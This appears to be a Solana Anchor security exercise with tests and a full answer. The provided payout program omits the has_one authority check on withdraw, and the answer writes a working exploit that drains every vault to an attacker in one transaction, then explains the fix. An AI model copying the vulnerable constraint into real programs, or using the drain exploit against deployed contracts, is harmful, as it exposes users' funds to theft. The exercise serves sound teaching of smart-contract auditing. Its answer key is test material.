# Problem 1315: Missing `has_one`, Drain Every Vault

- **Difficulty:** Medium
- **Topics:** Anchor, missing authority check, `has_one`, PDA `seeds` constraint, signer versus authority, exploit, lamport transfers, LiteSVM
- **Source:** Original. Read [Anchor: account constraints](https://www.anchor-lang.com/docs/references/account-constraints)
  and [`Signer`](https://docs.rs/anchor-lang/1.2.2/anchor_lang/accounts/signer/struct.Signer.html).

## Real-world context

**From security reviews:** Helius's guide to Solana program security lists signer, owner and
data-matching checks among the classes of vulnerabilities that auditors look for
([Helius: A Hitchhiker's Guide to Solana Program Security](https://helius.dev/blog/a-hitchhikers-guide-to-solana-program-security)).

A signature proves that someone approved the transaction, and a `seeds` check proves that the
account is the PDA it claims to be. Neither proves that the signer is the person the vault belongs
to. That comparison is what `has_one` does, and reviewers read every privileged instruction asking
which signature it needs and where the code compares that key with the one stored in the state.

## Problem

A payout program gives every user a `Vault { authority, balance, bump }`, a PDA with seeds
`[b"vault", authority]` that holds `balance` lamports on top of its rent-exempt minimum.

- `create_vault(initial)` and `deposit(amount)` (given, correct) move lamports from the
  authority into the vault and increase `balance`.
- `withdraw(amount)` (given, **vulnerable**) moves `amount` lamports from the vault to
  `recipient` and decreases `balance`. It fails with `VaultError::ZeroAmount` (6000) for 0, with
  `VaultError::OverLimit` (6001) above `MAX_WITHDRAW_PER_CALL` (1 SOL) and with
  `VaultError::InsufficientBalance` (6002) above `balance`.

The accounts of `withdraw` are `vault`, `authority` (a `Signer`) and `recipient`. The `vault`
account has `seeds = [b"vault", vault.authority]` and `bump = vault.bump`, so the program really
checks that the account is a vault PDA, and the call must be signed. The tests run real
transactions in [LiteSVM](https://docs.rs/litesvm/0.18.4/litesvm/struct.LiteSVM.html) against your
compiled program.

Write `exploit(attacker, vaults)`. `vaults` is what anyone can read from the chain: the address
and the current `balance` of other users' vaults. Return the instructions of **one transaction
that only the attacker signs** and that empties every listed vault completely, sending all the
lamports to the attacker's own wallet. A vault with balance 0 must not get an instruction
(`withdraw(0)` fails and would roll the whole transaction back). The helpers `vault_address`
and `withdraw_ix` are given.

## Examples

```text
cap per call: 1_000_000_000 lamports
vaults: Alice 2_500_000_000, Bob 1_000_000_000, Carol 0, Dave 400_000_000

exploit(attacker, vaults) sent as one transaction, signed by the attacker only -> ok
    attacker's wallet:  +3_900_000_000 lamports
    every vault:        balance 0, lamports = rent-exempt minimum
Alice's own withdraw(1) afterwards -> InsufficientBalance (6002)

vaults: Erin 2_000_000_000 -> exactly two withdrawals of 1_000_000_000, no third one
```

## Constraints

- Do not edit the program or the tests: the exploit works against the code as it is.
- Every instruction must be `withdraw`, and the only signer of the whole transaction (besides
  the fee payer, who is not the attacker) is the attacker.
- Amounts: use `u64` and no more instructions than needed (`ceil(balance / cap)` per vault).

## Hints

1. Which account does `withdraw` compare with the signer? Look for `has_one` or a
   `require_keys_eq!` in `Withdraw`.
2. The `vault` constraint takes the key for its seeds from the vault's own `authority` field. The
   attacker only has to satisfy `Signer`.
3. One call moves at most `MAX_WITHDRAW_PER_CALL`: a vault needs `balance / cap` full calls and,
   when there is a remainder, one more call for the remainder.

## Starter code

Write your code in [`anchor/practice/p1315_missing_has_one_drain/src/lib.rs`](../anchor/practice/p1315_missing_has_one_drain/src/lib.rs) (replace every `todo!(...)`, keep the tests unchanged), then build the program and run its tests:

```bash
cd anchor
cargo build-sbf --manifest-path practice/p1315_missing_has_one_drain/Cargo.toml
cargo test -p p1315_missing_has_one_drain_practice
```

```rust
use anchor_lang::prelude::*;
use anchor_lang::solana_program::instruction::Instruction;
use anchor_lang::{InstructionData, ToAccountMetas};

declare_id!("BpokKFUfsdxXWY5HhX9FDhocVN7BkEVzZmoVMRozWsVE");

pub const VAULT_SEED: &[u8] = b"vault";

/// The most lamports a single `withdraw` may move: 1 SOL.
pub const MAX_WITHDRAW_PER_CALL: u64 = 1_000_000_000;

#[program]
pub mod p1315_missing_has_one_drain {
    use super::*;

    pub fn create_vault(ctx: Context<CreateVault>, initial: u64) -> Result<()> {
        ctx.accounts.vault.set_inner(Vault {
            authority: ctx.accounts.authority.key(),
            balance: initial,
            bump: ctx.bumps.vault,
        });
        pay_into_vault(
            &ctx.accounts.system_program,
            &ctx.accounts.authority,
            &ctx.accounts.vault.to_account_info(),
            initial,
        )
    }

    pub fn deposit(ctx: Context<Deposit>, amount: u64) -> Result<()> {
        let vault = &mut ctx.accounts.vault;
        vault.balance = vault
            .balance
            .checked_add(amount)
            .ok_or(VaultError::Overflow)?;
        pay_into_vault(
            &ctx.accounts.system_program,
            &ctx.accounts.authority,
            &vault.to_account_info(),
            amount,
        )
    }

    pub fn withdraw(ctx: Context<Withdraw>, amount: u64) -> Result<()> {
        require!(amount > 0, VaultError::ZeroAmount);
        require!(amount <= MAX_WITHDRAW_PER_CALL, VaultError::OverLimit);
        let vault = &mut ctx.accounts.vault;
        vault.balance = vault
            .balance
            .checked_sub(amount)
            .ok_or(VaultError::InsufficientBalance)?;
        let vault_info = vault.to_account_info();
        let recipient_info = ctx.accounts.recipient.to_account_info();
        let remaining = vault_info
            .lamports()
            .checked_sub(amount)
            .ok_or(VaultError::InsufficientBalance)?;
        let credited = recipient_info
            .lamports()
            .checked_add(amount)
            .ok_or(VaultError::Overflow)?;
        **vault_info.try_borrow_mut_lamports()? = remaining;
        **recipient_info.try_borrow_mut_lamports()? = credited;
        Ok(())
    }
}

fn pay_into_vault<'info>(
    system_program: &Program<'info, System>,
    from: &Signer<'info>,
    vault: &AccountInfo<'info>,
    amount: u64,
) -> Result<()> {
    if amount == 0 {
        return Ok(());
    }
    anchor_lang::system_program::transfer(
        CpiContext::new(
            system_program.key(),
            anchor_lang::system_program::Transfer {
                from: from.to_account_info(),
                to: vault.clone(),
            },
        ),
        amount,
    )
}

#[derive(Accounts)]
pub struct CreateVault<'info> {
    #[account(
        init,
        payer = authority,
        space = 8 + Vault::INIT_SPACE,
        seeds = [VAULT_SEED, authority.key().as_ref()],
        bump
    )]
    pub vault: Account<'info, Vault>,
    #[account(mut)]
    pub authority: Signer<'info>,
    pub system_program: Program<'info, System>,
}

#[derive(Accounts)]
pub struct Deposit<'info> {
    #[account(
        mut,
        seeds = [VAULT_SEED, authority.key().as_ref()],
        bump = vault.bump,
        has_one = authority
    )]
    pub vault: Account<'info, Vault>,
    #[account(mut)]
    pub authority: Signer<'info>,
    pub system_program: Program<'info, System>,
}

#[derive(Accounts)]
pub struct Withdraw<'info> {
    #[account(mut, seeds = [VAULT_SEED, vault.authority.as_ref()], bump = vault.bump)]
    pub vault: Account<'info, Vault>,
    /// The caller. It has to sign.
    pub authority: Signer<'info>,
    #[account(mut)]
    pub recipient: SystemAccount<'info>,
}

#[account]
#[derive(InitSpace)]
pub struct Vault {
    pub authority: Pubkey,
    /// Lamports that the authority may withdraw (the vault holds them above its rent-exempt minimum).
    pub balance: u64,
    pub bump: u8,
}

#[error_code]
pub enum VaultError {
    #[msg("the amount must be greater than zero")]
    ZeroAmount,
    #[msg("a single withdrawal may not exceed MAX_WITHDRAW_PER_CALL")]
    OverLimit,
    #[msg("the vault balance is lower than the amount")]
    InsufficientBalance,
    #[msg("arithmetic overflow")]
    Overflow,
}

/// What anyone can read from the chain about a vault.
#[derive(Clone, Copy, Debug)]
pub struct VaultView {
    pub address: Pubkey,
    pub balance: u64,
}

pub fn vault_address(authority: &Pubkey) -> Pubkey {
    Pubkey::find_program_address(&[VAULT_SEED, authority.as_ref()], &ID).0
}

pub fn create_vault_ix(authority: Pubkey, initial: u64) -> Instruction {
    Instruction {
        program_id: ID,
        accounts: accounts::CreateVault {
            vault: vault_address(&authority),
            authority,
            system_program: anchor_lang::system_program::ID,
        }
        .to_account_metas(None),
        data: instruction::CreateVault { initial }.data(),
    }
}

/// `withdraw(amount)` on `vault`, signed by `authority`, paying `recipient`.
pub fn withdraw_ix(
    vault: Pubkey,
    authority: Pubkey,
    recipient: Pubkey,
    amount: u64,
) -> Instruction {
    Instruction {
        program_id: ID,
        accounts: accounts::Withdraw {
            vault,
            authority,
            recipient,
        }
        .to_account_metas(None),
        data: instruction::Withdraw { amount }.data(),
    }
}

/// The instructions of one transaction, signed only by `attacker`, that move the whole balance of
/// every vault in `vaults` to `attacker`.
pub fn exploit(attacker: Pubkey, vaults: &[VaultView]) -> Vec<Instruction> {
    todo!("Write your solution here")
}
```

## Tests

<details>
<summary>Show the tests used to check your solution</summary>

```rust
#[cfg(test)]
mod tests {
    use super::*;
    use anchor_lang::AccountDeserialize;
    use test_utils::*;

    const SOL: u64 = 1_000_000_000;

    struct Fixture {
        svm: LiteSVM,
        payer: Keypair,
    }

    fn fixture() -> Fixture {
        let (svm, payer) = test_utils::setup!(ID);
        Fixture { svm, payer }
    }

    /// A user with a vault holding `initial` lamports.
    fn user_with_vault(f: &mut Fixture, initial: u64) -> Keypair {
        let user = funded_keypair(&mut f.svm, 10 * SOL);
        send(
            &mut f.svm,
            &f.payer,
            &[create_vault_ix(user.pubkey(), initial)],
            &[&user],
        )
        .expect("create_vault");
        user
    }

    fn balance_of(f: &Fixture, address: Pubkey) -> u64 {
        let account = f.svm.get_account(&address).expect("vault exists");
        Vault::try_deserialize(&mut account.data.as_slice())
            .expect("a Vault")
            .balance
    }

    fn view(f: &Fixture, owner: &Keypair) -> VaultView {
        let address = vault_address(&owner.pubkey());
        VaultView {
            address,
            balance: balance_of(f, address),
        }
    }

    fn vault_rent(f: &Fixture) -> u64 {
        f.svm
            .minimum_balance_for_rent_exemption(8 + Vault::INIT_SPACE)
    }

    fn lamports(f: &Fixture, address: Pubkey) -> u64 {
        f.svm.get_balance(&address).unwrap_or(0)
    }

    /// Runs the exploit as one transaction signed by the attacker (and paid by the fee payer).
    fn attack(f: &mut Fixture, attacker: &Keypair, victims: &[&Keypair]) -> TransactionResult {
        let views: Vec<VaultView> = victims.iter().map(|v| view(f, v)).collect();
        let ixs = exploit(attacker.pubkey(), &views);
        send(&mut f.svm, &f.payer, &ixs, &[attacker])
    }

    #[test]
    fn exploit_drains_a_vault_that_is_larger_than_the_cap() {
        let mut f = fixture();
        let alice = user_with_vault(&mut f, 2_500_000_000);
        let attacker = funded_keypair(&mut f.svm, SOL);
        let rent = vault_rent(&f);
        assert_eq!(
            lamports(&f, vault_address(&alice.pubkey())),
            rent + 2_500_000_000
        );
        attack(&mut f, &attacker, &[&alice]).expect("the attack succeeds");
        assert_eq!(lamports(&f, attacker.pubkey()), SOL + 2_500_000_000);
        let vault = vault_address(&alice.pubkey());
        assert_eq!(balance_of(&f, vault), 0);
        assert_eq!(
            lamports(&f, vault),
            rent,
            "only the rent-exempt minimum is left"
        );
    }

    #[test]
    fn exploit_drains_several_vaults_in_one_transaction() {
        let mut f = fixture();
        let alice = user_with_vault(&mut f, 2_500_000_000);
        let bob = user_with_vault(&mut f, SOL);
        let dave = user_with_vault(&mut f, 400_000_000);
        let attacker = funded_keypair(&mut f.svm, SOL);
        attack(&mut f, &attacker, &[&alice, &bob, &dave]).expect("the attack succeeds");
        assert_eq!(lamports(&f, attacker.pubkey()), SOL + 3_900_000_000);
        for victim in [&alice, &bob, &dave] {
            let vault = vault_address(&victim.pubkey());
            assert_eq!(balance_of(&f, vault), 0);
            assert_eq!(lamports(&f, vault), vault_rent(&f));
        }
    }

    #[test]
    fn exploit_handles_balances_that_are_exact_multiples_of_the_cap() {
        let mut f = fixture();
        let erin = user_with_vault(&mut f, 2 * SOL);
        let frank = user_with_vault(&mut f, SOL);
        let attacker = funded_keypair(&mut f.svm, SOL);
        let views = [view(&f, &erin), view(&f, &frank)];
        let ixs = exploit(attacker.pubkey(), &views);
        assert_eq!(ixs.len(), 3, "ceil(balance / cap) instructions per vault");
        send(&mut f.svm, &f.payer, &ixs, &[&attacker]).expect("the attack succeeds");
        assert_eq!(lamports(&f, attacker.pubkey()), 4 * SOL);
    }

    #[test]
    fn exploit_skips_empty_vaults() {
        let mut f = fixture();
        let carol = user_with_vault(&mut f, 0);
        let dave = user_with_vault(&mut f, 400_000_000);
        let attacker = funded_keypair(&mut f.svm, SOL);
        attack(&mut f, &attacker, &[&carol, &dave]).expect("no zero-amount withdrawal");
        assert_eq!(lamports(&f, attacker.pubkey()), SOL + 400_000_000);
        let none = exploit(attacker.pubkey(), &[view(&f, &carol)]);
        assert!(none.is_empty(), "nothing to take from an empty vault");
    }

    #[test]
    fn only_the_attacker_signs_the_attack() {
        let mut f = fixture();
        let alice = user_with_vault(&mut f, 1_500_000_000);
        let attacker = funded_keypair(&mut f.svm, SOL);
        let ixs = exploit(attacker.pubkey(), &[view(&f, &alice)]);
        assert_eq!(ixs.len(), 2);
        for ix in &ixs {
            assert_eq!(ix.program_id, ID);
            let signers: Vec<Pubkey> = ix
                .accounts
                .iter()
                .filter(|meta| meta.is_signer)
                .map(|meta| meta.pubkey)
                .collect();
            assert_eq!(signers, vec![attacker.pubkey()]);
        }
        send(&mut f.svm, &f.payer, &ixs, &[&attacker]).expect("signed by the attacker only");
    }

    #[test]
    fn victims_lose_their_funds_and_cannot_withdraw_afterwards() {
        let mut f = fixture();
        let alice = user_with_vault(&mut f, 2_500_000_000);
        let alice_vault = vault_address(&alice.pubkey());
        let ix = withdraw_ix(alice_vault, alice.pubkey(), alice.pubkey(), 100_000_000);
        send(&mut f.svm, &f.payer, &[ix], &[&alice]).expect("an honest withdrawal works");
        assert_eq!(balance_of(&f, alice_vault), 2_400_000_000);
        let attacker = funded_keypair(&mut f.svm, SOL);
        attack(&mut f, &attacker, &[&alice]).expect("the attack succeeds");
        assert_eq!(lamports(&f, attacker.pubkey()), SOL + 2_400_000_000);
        let ix = withdraw_ix(alice_vault, alice.pubkey(), alice.pubkey(), 1);
        let result = send(&mut f.svm, &f.payer, &[ix], &[&alice]);
        assert_eq!(
            custom_error(&result),
            Some(u32::from(VaultError::InsufficientBalance))
        );
    }
}
```

</details>

## Answer

<details>
<summary>Show the answer</summary>

**Idea:** `Withdraw` looks protective: the account is a PDA derived from `vault.authority`, and a
`Signer` is required. But the seeds are derived from the authority that the vault itself stores,
so the check only proves that the account is a vault, not whose vault it is, and the `authority`
account is never compared with the stored key. Any wallet can therefore sign as "the authority"
and name any vault. The attacker passes their own key as `authority` and each victim's vault
as `vault`, and takes `min(remaining, cap)` per instruction until the vault is empty.

The fix is one constraint on the vault: `has_one = authority` (Anchor compares `vault.authority`
with the key of the `authority` account and fails with `ConstraintHasOne`), or seeds that use the
signer: `seeds = [b"vault", authority.key().as_ref()]`.

**Rust concepts:** `Vec` building with a loop, `u64::min`, `ToAccountMetas` and `InstructionData`
for client-side instructions, PDA derivation with `Pubkey::find_program_address`.

```rust
use anchor_lang::prelude::*;
use anchor_lang::solana_program::instruction::Instruction;
use anchor_lang::{InstructionData, ToAccountMetas};

declare_id!("BpokKFUfsdxXWY5HhX9FDhocVN7BkEVzZmoVMRozWsVE");

pub const VAULT_SEED: &[u8] = b"vault";

/// The most lamports a single `withdraw` may move: 1 SOL.
pub const MAX_WITHDRAW_PER_CALL: u64 = 1_000_000_000;

#[program]
pub mod p1315_missing_has_one_drain {
    use super::*;

    pub fn create_vault(ctx: Context<CreateVault>, initial: u64) -> Result<()> {
        ctx.accounts.vault.set_inner(Vault {
            authority: ctx.accounts.authority.key(),
            balance: initial,
            bump: ctx.bumps.vault,
        });
        pay_into_vault(
            &ctx.accounts.system_program,
            &ctx.accounts.authority,
            &ctx.accounts.vault.to_account_info(),
            initial,
        )
    }

    pub fn deposit(ctx: Context<Deposit>, amount: u64) -> Result<()> {
        let vault = &mut ctx.accounts.vault;
        vault.balance = vault
            .balance
            .checked_add(amount)
            .ok_or(VaultError::Overflow)?;
        pay_into_vault(
            &ctx.accounts.system_program,
            &ctx.accounts.authority,
            &vault.to_account_info(),
            amount,
        )
    }

    pub fn withdraw(ctx: Context<Withdraw>, amount: u64) -> Result<()> {
        require!(amount > 0, VaultError::ZeroAmount);
        require!(amount <= MAX_WITHDRAW_PER_CALL, VaultError::OverLimit);
        let vault = &mut ctx.accounts.vault;
        vault.balance = vault
            .balance
            .checked_sub(amount)
            .ok_or(VaultError::InsufficientBalance)?;
        let vault_info = vault.to_account_info();
        let recipient_info = ctx.accounts.recipient.to_account_info();
        let remaining = vault_info
            .lamports()
            .checked_sub(amount)
            .ok_or(VaultError::InsufficientBalance)?;
        let credited = recipient_info
            .lamports()
            .checked_add(amount)
            .ok_or(VaultError::Overflow)?;
        **vault_info.try_borrow_mut_lamports()? = remaining;
        **recipient_info.try_borrow_mut_lamports()? = credited;
        Ok(())
    }
}

fn pay_into_vault<'info>(
    system_program: &Program<'info, System>,
    from: &Signer<'info>,
    vault: &AccountInfo<'info>,
    amount: u64,
) -> Result<()> {
    if amount == 0 {
        return Ok(());
    }
    anchor_lang::system_program::transfer(
        CpiContext::new(
            system_program.key(),
            anchor_lang::system_program::Transfer {
                from: from.to_account_info(),
                to: vault.clone(),
            },
        ),
        amount,
    )
}

#[derive(Accounts)]
pub struct CreateVault<'info> {
    #[account(
        init,
        payer = authority,
        space = 8 + Vault::INIT_SPACE,
        seeds = [VAULT_SEED, authority.key().as_ref()],
        bump
    )]
    pub vault: Account<'info, Vault>,
    #[account(mut)]
    pub authority: Signer<'info>,
    pub system_program: Program<'info, System>,
}

#[derive(Accounts)]
pub struct Deposit<'info> {
    #[account(
        mut,
        seeds = [VAULT_SEED, authority.key().as_ref()],
        bump = vault.bump,
        has_one = authority
    )]
    pub vault: Account<'info, Vault>,
    #[account(mut)]
    pub authority: Signer<'info>,
    pub system_program: Program<'info, System>,
}

#[derive(Accounts)]
pub struct Withdraw<'info> {
    #[account(mut, seeds = [VAULT_SEED, vault.authority.as_ref()], bump = vault.bump)]
    pub vault: Account<'info, Vault>,
    /// The caller. It has to sign.
    pub authority: Signer<'info>,
    #[account(mut)]
    pub recipient: SystemAccount<'info>,
}

#[account]
#[derive(InitSpace)]
pub struct Vault {
    pub authority: Pubkey,
    /// Lamports that the authority may withdraw (the vault holds them above its rent-exempt minimum).
    pub balance: u64,
    pub bump: u8,
}

#[error_code]
pub enum VaultError {
    #[msg("the amount must be greater than zero")]
    ZeroAmount,
    #[msg("a single withdrawal may not exceed MAX_WITHDRAW_PER_CALL")]
    OverLimit,
    #[msg("the vault balance is lower than the amount")]
    InsufficientBalance,
    #[msg("arithmetic overflow")]
    Overflow,
}

/// What anyone can read from the chain about a vault.
#[derive(Clone, Copy, Debug)]
pub struct VaultView {
    pub address: Pubkey,
    pub balance: u64,
}

pub fn vault_address(authority: &Pubkey) -> Pubkey {
    Pubkey::find_program_address(&[VAULT_SEED, authority.as_ref()], &ID).0
}

pub fn create_vault_ix(authority: Pubkey, initial: u64) -> Instruction {
    Instruction {
        program_id: ID,
        accounts: accounts::CreateVault {
            vault: vault_address(&authority),
            authority,
            system_program: anchor_lang::system_program::ID,
        }
        .to_account_metas(None),
        data: instruction::CreateVault { initial }.data(),
    }
}

/// `withdraw(amount)` on `vault`, signed by `authority`, paying `recipient`.
pub fn withdraw_ix(
    vault: Pubkey,
    authority: Pubkey,
    recipient: Pubkey,
    amount: u64,
) -> Instruction {
    Instruction {
        program_id: ID,
        accounts: accounts::Withdraw {
            vault,
            authority,
            recipient,
        }
        .to_account_metas(None),
        data: instruction::Withdraw { amount }.data(),
    }
}

/// The instructions of one transaction, signed only by `attacker`, that move the whole balance of
/// every vault in `vaults` to `attacker`.
pub fn exploit(attacker: Pubkey, vaults: &[VaultView]) -> Vec<Instruction> {
    let mut instructions = Vec::new();
    for view in vaults {
        let mut remaining = view.balance;
        while remaining > 0 {
            let amount = remaining.min(MAX_WITHDRAW_PER_CALL);
            instructions.push(withdraw_ix(view.address, attacker, attacker, amount));
            remaining -= amount;
        }
    }
    instructions
}
```

Full tested solution: [`anchor/solutions/p1315_missing_has_one_drain/src/lib.rs`](../anchor/solutions/p1315_missing_has_one_drain/src/lib.rs)

</details>
